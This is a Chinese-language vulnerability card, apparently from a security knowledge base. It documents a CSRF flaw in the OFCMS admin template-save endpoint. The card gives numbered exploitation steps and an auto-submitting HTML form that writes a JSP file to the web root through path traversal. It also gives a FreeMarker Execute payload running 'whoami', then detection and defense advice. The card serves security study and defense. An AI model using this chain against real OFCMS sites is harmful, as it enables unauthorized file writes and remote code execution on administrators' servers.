---
id: web-generic-csrf-ofcms-template-save-arbitrary-file-write
title: OFCMS 后台模板保存接口无 CSRF Token：跨站表单借管理员会话写 JSP 或模板到 Web 根
type: scenario
domain: web
path: web/generic/csrf
technique: ofcms-csrf-template-save-file-write
aliases:
- OFCMS CSRF 写文件
- template save CSRF
- 模板保存跨站请求
- CSRF 写 JSP
tags:
- java
- ofcms
- jfinal
- csrf
- template-save
- arbitrary-file-write
- rce
cve: []
severity: high
confidence: medium
status: verified
created: '2026-11-15'
updated: '2026-11-15'
verification:
  verified_by: verifier-V804
  verified_at: '2026-11-15T06:18:09+08:00'
  notes: 已对照原文全文与 44 张图片核对：模板保存请求无 CSRF-Token、TemplateController#save 对 res_path/dirs/file_name/file_content 无校验、FileUtils.writeString 落盘、原文 Burp CSRF PoC（form action /ofcms-admin/admin/cms/template/save.json，res_path=/，dirs=../../../../，file_name=csrf.jsp）与 Web 根出现 csrf.jsp/shell.jsp 的截图均一致。卡片已注明 SameSite=Lax 边界与“原文只演示 csrf.jsp 落盘、未展示写 JSP 后命令回显”，RCE 为同接口能力组合推断，confidence=medium 合理。dedup_review 成立：ofcms 模板读写卡为直接持会话访问，本卡为跨站借管理员会话。未验证点：未实测 SameSite 行为与 JSP 解析；未给版本；frontmatter 无 sources/source_url；未复跑 PoC。
---

## 一句话结论

OFCMS 后台的 `/admin/cms/template/save.json` 模板保存接口没有 CSRF Token，也没有可靠的 Referer/Origin 校验，攻击者可以构造自动提交的表单，让已登录管理员在访问恶意页面时以管理员会话把 `file_name`/`file_content` 写到 `dirs` 指定的路径；该接口本身无后缀过滤且允许路径穿越，把 JSP 或 FreeMarker 模板写入 Web 根即可形成 CSRF → 任意文件写入 → RCE 的链。

## 原理

- **CSRF 成立条件**：后台保存模板是状态改变请求，请求体只带 `res_path`、`dirs`、`file_name`、`file_content`，没有 CSRF Token；服务端也不校验请求来源。浏览器访问攻击者页面时，表单自动提交并自动携带目标站点的会话 Cookie，服务端按当前管理员身份执行保存。
- **保存逻辑可被复用**：`TemplateController#save` 把 `dirs` 拼到站点模板根，`file_name` 与 `file_content` 完全来自请求；`file_content` 用原始 `getRequest().getParameter` 获取并只把 `&lt;`/`&gt;` 还原，没有任何后缀、内容或路径校验。因此跨站请求同样能享受该接口的路径穿越与任意内容写入能力。
- **升级为 RCE**：把 `dirs` 按模板根到 Web 根的层级写成 `../`，`file_name` 写 `csrf.jsp`，`file_content` 写 JSP 代码，即可在 Web 根落一个可解析的 JSP；若写的是 FreeMarker 模板，则写入 `<#assign ex="freemarker.template.utility.Execute"?new()>${ex("cmd")}`，访问该模板时执行命令。
- **为什么是 CSRF 而不是普通文件上传**：攻击者不需要目标凭据，也不直接访问接口；利用的是管理员浏览器自动携带的会话。危害取决于管理员是否会访问恶意页面，以及浏览器是否在跨站请求中发送会话 Cookie。
- **SameSite 边界**：现代浏览器默认 `SameSite=Lax` 时，跨站 POST 不携带 Cookie，该链需要目标 Cookie 为 `SameSite=None`（且 Secure）或旧浏览器/未启用 Lax 的环境；若攻击者页面能部署在同一站点（子域/同站 XSS 注入点），则不受 Lax 限制。

## 触发条件

- 目标为 OFCMS 且管理员已登录后台，会话 Cookie 在跨站 POST 中会被发送（SameSite=None/旧浏览器）或攻击页面与目标同站。
- 模板保存接口无 CSRF Token、无 Origin/Referer 校验。
- `dirs` 可穿越到 Web 根或模板目录，`file_name`/`file_content` 无后缀与内容限制。
- Web 容器会解析写入的 JSP，或模板引擎允许 `?new Execute`。

## 利用步骤

1. 以管理员身份抓取模板保存请求：`POST /ofcms-admin/admin/cms/template/save.json`，确认字段 `res_path`、`dirs`、`file_name`、`file_content` 且无 CSRF Token。
2. 计算模板根到 Web 根的相对层级，构造 `dirs=../../../../`（按实际路径调整），`res_path=/`，`file_name=csrf.jsp`。
3. 生成自动提交表单（恶意页面），`file_content` 填 JSP 或 FreeMarker 模板 payload；托管在攻击者站点或同站注入点。
4. 诱导已登录管理员访问；表单自动 POST，服务端以管理员会话写入文件。
5. 访问 `/csrf.jsp` 验证命令回显；若写的是模板，访问对应模板触发；结束后清理文件。

## PoC

```html
<html>
<body onload="document.forms[0].submit()">
  <form action="http://target:8081/ofcms-admin/admin/cms/template/save.json" method="POST">
    <input type="hidden" name="res_path" value="/">
    <input type="hidden" name="dirs" value="../../../../">
    <input type="hidden" name="file_name" value="csrf.jsp">
    <input type="hidden" name="file_content" value="<% out.print(1+1); %>">
  </form>
</body>
</html>
```

```text
# 写模板变体（FreeMarker）：
# file_name=csrf.html
# file_content=<#assign ex="freemarker.template.utility.Execute"?new()>${ex("whoami")}
# 访问对应模板页面触发命令执行
```

## 变体与关联

- 变体：若接口接受 GET，可改用 `<img src="...">` 或 302 跳转触发；若只解析表单，可用 `enctype=text/plain` 构造 JSON 型 CSRF（视后端解析方式）。
- 变体：同站 XSS/子域可写页面可绕过 SameSite=Lax，把跨站变为同站请求。
- 关联：[[web-generic-csrf-missing-token-state-changing-endpoint]]（缺失 Token 的通用 CSRF）、[[web-generic-file-inclusion-ofcms-template-read-write-path-traversal]]（同一保存接口的直接访问与路径穿越细节）、[[web-generic-csrf-json-text-plain-form-enctype]]（JSON/纯文本表单 CSRF 载体）。
- 边界：SameSite=Lax/Strict 会阻断跨站 POST Cookie；原文的 CSRF PoC 演示了文件写入（csrf.jsp 落盘），但未展示通过 CSRF 写 JSP 后的命令回显，RCE 为按同一接口能力组合推断，confidence 标 medium。

## 检测与防御

- 防御：所有后台状态改变请求加入随机 CSRF Token 并绑定会话；校验 Origin/Referer（白名单）；会话 Cookie 设置 `SameSite=Lax/Strict` 与 HttpOnly。
- 防御：模板保存接口对路径做规范化与根目录包含校验，限制文件后缀与内容；模板目录禁止脚本解析。
- 检测：模板保存请求的 Referer/Origin 为外站或缺失；同一会话在短时间内保存 `jsp`/`ftl` 等敏感文件；Web 根出现新 JSP/模板文件；管理员浏览外链后出现写文件行为。
